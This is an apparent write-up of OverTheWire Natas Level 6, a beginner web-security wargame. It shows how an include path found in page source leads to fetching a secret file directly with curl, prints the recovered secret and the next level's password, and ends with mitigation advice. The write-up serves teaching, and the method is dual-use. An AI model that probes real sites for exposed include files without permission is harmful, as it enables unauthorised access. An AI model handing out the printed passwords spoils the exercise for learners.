# OverTheWire Natas — Level 6

**Platform:** OverTheWire Natas (free web wargame — no account, no payment)
**Lab type:** Web security / exposed include file
**Difficulty:** Beginner
**Solved:** 9 December 2026
**Connection:** `http://natas6.natas.labs.overthewire.org/` (password from Level 5)

## Objective

Find the password for natas7. The page has a form asking for a "secret".

## Solution

1. Log in as `natas6` (password from Level 5). The page shows only a form: "Input secret".
2. View the page source (`index-source.html`). The PHP includes the secret from a file:
   ```php
   include "includes/secret.inc";
   ```
   The included file is inside the web root, so it can be requested directly:
   ```
   curl -u natas6:<password> http://natas6.natas.labs.overthewire.org/includes/secret.inc
   ```
   Output:
   ```php
   <?
   $secret = "FOEIUWGHFEEUHOFUOIU";
   ?>
   ```
   (The PHP source is returned as plain text because `.inc` files are not executed by the server.)
3. Submit the secret in the form:
   ```
   curl -u natas6:<password> -d "secret=FOEIUWGHFEEUHOFUOIU&submit=1" http://natas6.natas.labs.overthewire.org/
   ```
   Output:
   ```
   Access granted. The password for natas7 is B1szg95UcTnrzwnF3i3TzYHlyYh8iBV0
   ```

## Result

Password for natas7: `B1szg95UcTnrzwnF3i3TzYHlyYh8iBV0` — verified by logging in as natas7 (HTTP 200).

## Practical Explanation

- **Included files must stay out of the web root:** `secret.inc` holds the secret, but because it sits under the document root and has an extension the server does not execute, anyone can download it as text.
- **"Nobody knows the path" is not protection:** the include path was right there in the page source.

## Lessons Learned

- Read the source: include/require paths point straight at the secret.
- Try requesting included files directly — a `.inc` file is often served as plain text.

## Mitigation

- Keep configuration and include files outside the web root, or block them in the server config.
- Never store secrets in files the web server can serve.
